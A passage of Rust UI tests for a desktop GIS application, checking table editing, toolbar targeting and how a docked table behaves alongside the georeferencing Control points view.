            Dataset::new("Notes", GeometryType::None, vec![Field::new("alpha", FieldType::Text), Field::new("beta", FieldType::Text)]);
        tb_ds.push(None, vec![V::Text("a".into()), V::Text("b".into())]);
        let tid = app.session.project.add_table(tb_ds);
        app.session.table_standalone = Some(tid);
        app.session.map_mut().editing.settings.enabled = true;
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(4);
        h.get_by_label("alpha").click_secondary();
        h.run_steps(2);
        let weak = h.state().session.project.table(tid).unwrap().dataset.features.allocation_key();
        assert_eq!(weak.strong_count(), 1);
        let seen = Arc::new(AtomicUsize::new(0));
        let seen_c = Arc::clone(&seen);
        let weak_c = weak.clone();
        h.get_by_label("Delete Field").click();
        let ((), fired) = rustgis_engine::data::before_rows_copy(
            Box::new(move || {
                seen_c.store(weak_c.strong_count(), Ordering::SeqCst);
            }),
            || h.step(),
        );
        // Removing a column copies nothing shared; the Undo snapshot alone keeps the old rows.
        assert!(!fired);
        assert_eq!(weak.strong_count(), 1, "table::show must not hold an extra Dataset Arc across edit.deleteField");
    }

    /// The table toolbar's Switch selection, Select By Attributes, Add field and Calculate field
    /// act on the table's layer, even when Layers has another layer selected.
    #[test]
    fn table_toolbar_targets_the_tables_layer_not_the_layers_pane() {
        use rustgis_engine::data::{FieldType, GeometryType};
        let make = |name: &str, n: usize| {
            let mut ds =
                Dataset::new(name, GeometryType::Point, vec![Field::new("Name", FieldType::Text), Field::new("Pop", FieldType::Integer)]);
            for i in 0..n {
                ds.push(None, vec![V::Text(format!("r{i}")), V::Int(i as i64)]);
            }
            ds
        };
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let cities = app.session.map_mut().add_dataset(make("Cities", 2));
        let lakes = app.session.map_mut().add_dataset(make("Lakes", 3));
        app.run("edit.enable", json!({"on": true})).unwrap();
        app.session.table_layer = Some(cities);
        app.session.active_layer = Some(lakes);
        // The table alone, without the ribbon's own Select By Attributes button.
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1200.0, 900.0)).with_max_steps(64).with_step_dt(0.25).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                show(app, ui);
            },
            app,
        );
        h.run_steps(6);

        h.get_by_label("Switch selection").click();
        h.run_steps(3);
        assert_eq!(h.state().session.map().layer(cities).unwrap().selection, [0, 1]);
        assert!(h.state().session.map().layer(lakes).unwrap().selection.is_empty(), "Layers' pick keeps its own selection");

        h.get_by_label("Select By Attributes").click();
        h.run_steps(3);
        let d = &h.state().dialogs;
        assert_eq!((d.open, d.layer.as_str()), (Some("selectByAttributes"), "Cities"));
        h.state_mut().dialogs.open = None;
        h.run_steps(2);

        h.get_by_label("Add field").click();
        h.run_steps(3);
        let d = &h.state().dialogs;
        assert_eq!((d.open, d.layer.as_str()), (Some("addField"), "Cities"));
        assert_eq!(d.field_layer.map(|(id, _)| id), Some(cities));
        h.state_mut().dialogs.open = None;
        h.run_steps(2);

        h.get_by_label("Calculate field").click();
        h.run_steps(3);
        let d = &h.state().dialogs;
        assert_eq!((d.open, d.layer.as_str(), d.a.as_str()), (Some("calculateField"), "Cities", "Pop"));
        assert_eq!(d.field_layer.map(|(id, _)| id), Some(cities));
    }

    fn georef_dock_harness(app: RustGisApp) -> egui_kittest::Harness<'static, RustGisApp> {
        let mut fonts = false;
        egui_kittest::Harness::builder().with_size(vec2(1200.0, 900.0)).build_ui_state(
            move |ui, app: &mut RustGisApp| {
                if !fonts {
                    crate::theme::install_fonts(ui.ctx(), &[], None);
                    fonts = true;
                    return;
                }
                crate::analysispane::workflows(app, ui, &Tokens::light());
                show(app, ui);
            },
            app,
        )
    }

    fn app_with_georef_points() -> RustGisApp {
        let mut app = RustGisApp::with_sample();
        let grid = "bmNvbHMgMgpucm93cyAyCnhsbGNvcm5lciAwCnlsbGNvcm5lciAwCmNlbGxzaXplIDEKTk9EQVRBX3ZhbHVlIC05OTk5CjEgMgozIDQK";
        app.run("layer.addDataBytes", json!({"fileName": "grid.asc", "data": grid})).unwrap();
        app.run_ui("ui.georeference", &json!({"layer": "grid"})).unwrap();
        app.workflow.georef.push((true, ["0".into(), "0".into(), "10".into(), "50".into()]));
        app
    }

    /// Reopening the same standalone table from Contents/Catalog brings it in front of Control points.
    #[test]
    fn reopening_same_standalone_table_brings_it_in_front_of_control_points() {
        let mut app = app_with_georef_points();
        let added = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nAlpha\n"})).unwrap();
        let tid = added["id"].as_u64().unwrap() as u32;
        open_standalone(&mut app, tid);
        let mut h = georef_dock_harness(app);
        h.run_steps(3);
        assert_eq!(h.state().table.dock_front, DockFront::Points, "points arrive in front");
        open_standalone(h.state_mut(), tid);
        h.run_steps(3);
        assert_eq!(h.state().table.dock_front, DockFront::Table, "reopening the same standalone table brings it in front");
    }

    /// Closing a docked table while Control points is in front discards its cell draft and reports unwritten buffered text.
    #[test]
    fn closing_table_behind_control_points_discards_draft_and_notifies() {
        let mut app = app_with_georef_points();
        app.run("table.open", json!({"layer": "Cities"})).unwrap();
        let view = showing(&app).unwrap();
        let schema = app.session.map().layer_by_name("Cities").unwrap().dataset.fields.clone();
        app.table.editing = Some(CellEdit {
            view,
            fid: 1,
            col: 0,
            schema,
            table_instance: None,
            text: "draft".into(),
            was: "old".into(),
            touched: true,
            focus: false,
            early: None,
            typed: vec![egui::Event::Text("lost".into())],
            waited: 0,
            place: Some(0),
        });
        let mut h = georef_dock_harness(app);
        h.run_steps(3);
        assert_eq!(h.state().table.dock_front, DockFront::Points);
        h.state_mut().run("table.close", Value::Null).unwrap();
        h.run_steps(2);
        assert!(h.state().table.editing.is_none(), "closing drops the draft even behind Control points");
        assert!(h.state().session.notices.iter().any(|n| n.text.contains("lost")), "buffered unwritten text is reported");
    }

    /// Convert Field to Dates stays visible while Control points is in front of the dock.
    #[test]
    fn convert_dates_dialog_stays_visible_while_control_points_are_in_front() {
        use rustgis_engine::data::{FieldType, GeometryType};
        let mut app = app_with_georef_points();
        let mut ds = Dataset::new("Events", GeometryType::Point, vec![Field::new("When", FieldType::Text)]);
        ds.push(None, vec![V::Text("2026-01-15".into())]);
        let lid = app.session.map_mut().add_dataset(ds.clone());
        app.session.table_layer = Some(lid);
        let view = showing(&app).unwrap();
        app.table.opened = app.session.opened;
        app.table.dates = Some(dates::Dialog::new(view, None, ds, 0, "date", json!({"layer": lid, "field": "When"})));
        let mut h = georef_dock_harness(app);
        h.run_steps(4);
        assert_eq!(h.state().table.dock_front, DockFront::Points);
        assert!(
            h.query_by_label("Choose what the text means. Dates are never guessed.").is_some(),
            "Convert Field to Dates remains drawn while Control points are in front"
        );
    }

    /// A pending Tab in a docked table behind Control points is ended and does not steal keys via `hold_typing`.
    #[test]
    fn pending_tab_behind_control_points_does_not_capture_keys() {
        let mut app = app_with_georef_points();
        app.run("table.open", json!({"layer": "Cities"})).unwrap();
        let view = showing(&app).unwrap();
        let mut h = georef_dock_harness(app);
        h.run_steps(3);
        assert_eq!(h.state().table.dock_front, DockFront::Points);
        h.state_mut().table.tab =
            Some(Tab { view, table_instance: None, fid: 1, col: 0, back: false, typed: vec![egui::Event::Text("abc".into())] });
        // While Control points are in front of a docked table, hold_typing leaves key events alone.
        let ctx = h.ctx.clone();
        ctx.input_mut(|i| i.events.push(egui::Event::Text("x".into())));
        hold_typing(h.state_mut(), &ctx, false);
        assert!(
            h.ctx.input(|i| i.events.iter().any(|e| matches!(e, egui::Event::Text(s) if s == "x"))),
            "hold_typing must not steal keys while the docked table is behind Control points"
        );
        // Drawing the dock with Control points in front clears the pending Tab, queued table keys, and reports stranded text.
        h.state_mut().table.keys.push(egui::Key::ArrowDown);
        h.run_steps(2);
        assert!(h.state().table.tab.is_none());
        assert!(h.state().table.keys.is_empty(), "queued table keys are dropped while Control points are in front");
        assert!(h.state().session.notices.iter().any(|n| n.text.contains("abc")));
    }
}
